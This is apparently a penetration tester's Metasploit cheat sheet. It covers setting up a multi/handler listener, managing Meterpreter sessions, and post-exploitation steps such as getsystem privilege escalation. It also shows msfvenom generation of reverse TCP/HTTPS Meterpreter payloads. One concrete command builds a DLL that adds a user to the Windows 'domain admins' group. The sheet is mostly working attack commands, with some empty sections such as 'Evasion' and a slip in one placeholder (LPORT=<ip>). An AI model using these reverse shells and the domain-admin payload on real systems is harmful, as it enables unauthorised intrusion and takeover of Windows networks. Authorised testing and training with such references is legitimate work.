

# Meterpreter
--- 
## Session Handling
### Listener Creation
```
use exploit/multi/handler
set PAYLOAD <payload>
set LHOST <ip>
set LPORT <port>
set ExitOnSession false
exploit -j
```
### Session Management
**List sessions**
```
sessions -l
```
**Interact with session**
```
sessions -i <id>
```
**Background session (from meterpreter)**
```
background
```
**Kill session**
```
sessions -k <id>
```
**Kill all sessions**
```
sessions -K
```
**Run single command on session**
```
sessions -c "<command>" -i <id>
```

---
## Post Exploitation
### Enumeration
**User**
```
getuid
```
**System**
### Privilege Escalation
**getsystem**
```
use priv
getsystem -h
getsystem -t 0
```
**Manual meterpreter post exploit**
```
search exploit/windows/local
```
> set SESSION to the session the privesc method should be executed within, and set a payload that will work for the currently listening handler.


---
## Payload Generation

> Generate payloads with the below command:
```
msfvenom -p <payload> LHOST=<ip> LPORT=<ip> -f <format> -o <outfile>
```
### Payloads
#### Meterpreter
##### Staged
**TCP** 
```
windows/meterpreter/reverse_tcp
```
**HTTPS** 
```
windows/meterpreter/reverse_https
```
##### Stageless
**TCP** 
```
windows/meterpreter_reverse_tcp
```
**HTTPS** 
```
windows/meterpreter_reverse_https
```
---


# Other Shells
## Simple Shells

# Payload Generation
```
msfvenom -p windows/x64/exec cmd='net group "domain admins" netadm /add /domain' -f dll -o adduser.dll

```
# Evasion
